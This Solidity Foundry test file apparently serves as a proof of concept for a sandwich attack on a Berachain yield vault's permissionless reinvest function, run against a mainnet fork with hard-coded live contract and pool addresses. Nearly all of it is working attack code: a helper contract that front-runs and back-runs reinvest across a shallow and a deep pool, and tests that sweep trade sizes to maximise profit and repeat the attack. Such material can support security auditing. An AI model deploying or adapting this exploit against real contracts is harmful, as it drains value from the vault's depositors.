// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import {Test, console2} from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWBERA is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
interface IVault {
    function reinvest() external;
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
}
interface IUniV3Pool {
    function slot0() external view returns (uint160 sqrtPriceX96, int24 tick, uint16 observationIndex, uint16 observationCardinality, uint16 observationCardinalityNext, uint8 feeProtocol, bool unlocked);
    function liquidity() external view returns (uint128);
    function fee() external view returns (uint24);
}

contract SandwichHelper {
    address constant WBERA = 0x6969696969696969696969696969696969696969;
    address constant IBGT  = 0xac03CABA51e17c86c921E1f6CBFBdC91F8BB2E6b;
    address constant ROUTER= 0xEd158C4b336A6FCb5B193A5570e3a571f6cbe690;
    address constant VAULT = 0x9A6125b077F1bAf6F7F4936DEDC5C2765393b867;
    address constant SHALLOW=0x03Ea726B2fcF01C9819A9ECAACc81f3Aa1cBd89B;
    address constant DEEP   =0x12bf773F18cEC56F14e7cb91d82984eF5A3148EE;

    function swap(address tin, address tout, uint24 fee, uint256 amt, uint256 minOut) internal returns (uint256 out) {
        out = ISwapRouter(ROUTER).exactInputSingle(ISwapRouter.ExactInputSingleParams({
            tokenIn: tin, tokenOut: tout, fee: fee, recipient: address(this),
            deadline: block.timestamp, amountIn: amt, amountOutMinimum: minOut, sqrtPriceLimitX96: 0
        }));
    }

    // X wei WBERA already transferred to this contract. Runs full atomic cycle, sends all WBERA back to caller.
    function attack(uint256 x, bool doReinvest, uint256 minProfit) external returns (uint256 profit, uint256 wEnd, uint256 ibgtEnd) {
        IERC20(WBERA).approve(ROUTER, type(uint256).max);
        IERC20(IBGT).approve(ROUTER, type(uint256).max);
        uint256 wStart = IERC20(WBERA).balanceOf(address(this));
        // 1. buy iBGT on deep pool
        uint256 ib = swap(WBERA, IBGT, 3000, x, 0);
        // 2. sell iBGT into shallow pool
        swap(IBGT, WBERA, 20000, ib, 0);
        // 3. permissionless reinvest (optional for control)
        if (doReinvest) IVault(VAULT).reinvest();
        // 4. buy iBGT back from shallow with all WBERA
        uint256 w1 = IERC20(WBERA).balanceOf(address(this));
        uint256 ib2 = swap(WBERA, IBGT, 20000, w1, 0);
        // 5. sell all iBGT on deep pool
        swap(IBGT, WBERA, 3000, ib2, 0);
        wEnd = IERC20(WBERA).balanceOf(address(this));
        ibgtEnd = IERC20(IBGT).balanceOf(address(this));
        require(wEnd >= wStart + minProfit, "PROFIT_BELOW_MIN");
        profit = wEnd - wStart;
        IERC20(WBERA).transfer(msg.sender, wEnd);
        if (ibgtEnd > 0) IERC20(IBGT).transfer(msg.sender, ibgtEnd);
    }
    // control: same swaps without reinvest
    function controlNoReinvest(uint256 x) external returns (int256 pnl, uint256 wEnd) {
        IERC20(WBERA).approve(ROUTER, type(uint256).max);
        IERC20(IBGT).approve(ROUTER, type(uint256).max);
        uint256 wStart = IERC20(WBERA).balanceOf(address(this));
        uint256 ib = swap(WBERA, IBGT, 3000, x, 0);
        swap(IBGT, WBERA, 20000, ib, 0);
        uint256 w1 = IERC20(WBERA).balanceOf(address(this));
        uint256 ib2 = swap(WBERA, IBGT, 20000, w1, 0);
        swap(IBGT, WBERA, 3000, ib2, 0);
        wEnd = IERC20(WBERA).balanceOf(address(this));
        pnl = int256(wEnd) - int256(wStart);
        IERC20(WBERA).transfer(msg.sender, wEnd);
    }
}

contract BeracanaFreshTest is Test {
    address constant WBERA = 0x6969696969696969696969696969696969696969;
    address constant IBGT  = 0xac03CABA51e17c86c921E1f6CBFBdC91F8BB2E6b;
    address constant VAULT = 0x9A6125b077F1bAf6F7F4936DEDC5C2765393b867;
    address constant STRATEGY=0x78beda3a06443f51718d746aDe95b5fAc094633E;
    address constant SHALLOW=0x03Ea726B2fcF01C9819A9ECAACc81f3Aa1cBd89B;
    address constant DEEP   =0x12bf773F18cEC56F14e7cb91d82984eF5A3148EE;
    uint256 constant PIN = 30564265;

    SandwichHelper helper;
    address attacker = address(0xA11CE);

    function setUp() public {
        vm.createSelectFork("https://rpc.berachain.com", PIN);
        helper = new SandwichHelper();
        deal(WBERA, attacker, 1000 ether);
        vm.prank(attacker);
        IERC20(WBERA).approve(address(helper), type(uint256).max);
    }

    function logState(string memory tag) internal view {
        console2.log(tag, "block", block.number);
        console2.log("  vault iBGT", IERC20(IBGT).balanceOf(VAULT));
        console2.log("  strategy iBGT", IERC20(IBGT).balanceOf(STRATEGY));
        console2.log("  vault totalAssets", IVault(VAULT).totalAssets());
        console2.log("  shallow WBERA", IERC20(WBERA).balanceOf(SHALLOW));
        console2.log("  shallow iBGT", IERC20(IBGT).balanceOf(SHALLOW));
        console2.log("  deep WBERA", IERC20(WBERA).balanceOf(DEEP));
        console2.log("  deep iBGT", IERC20(IBGT).balanceOf(DEEP));
    }

    function test_fresh_state_and_reinvest_trace() public {
        logState("PRE");
        uint256 g0 = gasleft();
        uint256 vaultIbgtBefore = IERC20(IBGT).balanceOf(VAULT);
        uint256 stratBefore = IERC20(IBGT).balanceOf(STRATEGY);
        IVault(VAULT).reinvest();
        uint256 gUsed = g0 - gasleft();
        console2.log("reinvest gas", gUsed);
        console2.log("vault iBGT after", IERC20(IBGT).balanceOf(VAULT));
        console2.log("vault iBGT delta", IERC20(IBGT).balanceOf(VAULT) - vaultIbgtBefore);
        console2.log("strategy iBGT after", IERC20(IBGT).balanceOf(STRATEGY));
        console2.log("strategy delta", IERC20(IBGT).balanceOf(STRATEGY) - stratBefore);
        logState("POST_REINVEST_ONLY");
    }

    function test_optimize_grid() public {
        uint256[15] memory xs = [uint256(0.001 ether), 0.005 ether, 0.01 ether, 0.02 ether, 0.05 ether, 0.1 ether, 0.2 ether, 0.5 ether, 1 ether, 2 ether, 5 ether, 10 ether, 20 ether, 50 ether, 100 ether];
        uint256 snap = vm.snapshotState();
        for (uint256 i = 0; i < xs.length; i++) {
            uint256 x = xs[i];
            vm.prank(attacker);
            IERC20(WBERA).transfer(address(helper), x);
            uint256 g0 = gasleft();
            vm.prank(attacker);
            (uint256 profit, uint256 wEnd, uint256 ibEnd) = helper.attack(x, true, 0);
            uint256 gasUsed = g0 - gasleft();
            console2.log("GRID x", x);
            console2.log("  profit", profit);
            console2.log("  wEnd", wEnd);
            console2.log("  ibEnd", ibEnd);
            console2.log("  gasUsed", gasUsed);
            vm.revertToState(snap);
            // re-approve after revert? helper state reverted, but attacker approval to helper occurred before snap so persists? snap after approval yes.
        }
    }

    function test_control_no_reinvest() public {
        uint256[6] memory xs = [uint256(0.05 ether), 0.1 ether, 0.2 ether, 0.5 ether, 1 ether, 2 ether];
        uint256 snap = vm.snapshotState();
        for (uint256 i = 0; i < xs.length; i++) {
            vm.prank(attacker);
            IERC20(WBERA).transfer(address(helper), xs[i]);
            vm.prank(attacker);
            (int256 pnl, uint256 wEnd) = helper.controlNoReinvest(xs[i]);
            console2.log("CTRL x", xs[i]);
            console2.log("  pnl", pnl);
            console2.log("  wEnd", wEnd);
            vm.revertToState(snap);
        }
    }

    function test_two_reinvests() public {
        uint256 x = 0.05 ether;
        uint256 snap = vm.snapshotState();
        for (uint256 round = 1; round <= 3; round++) {
            vm.prank(attacker);
            IERC20(WBERA).transfer(address(helper), x);
            vm.prank(attacker);
            (uint256 profit,,) = helper.attack(x, true, 0);
            console2.log("ROUND", round);
            console2.log("  profit", profit);
            console2.log("  vault iBGT", IERC20(IBGT).balanceOf(VAULT));
            console2.log("  strategy iBGT", IERC20(IBGT).balanceOf(STRATEGY));
        }
        // without resetting; state evolved
        snap; // silence
    }
}
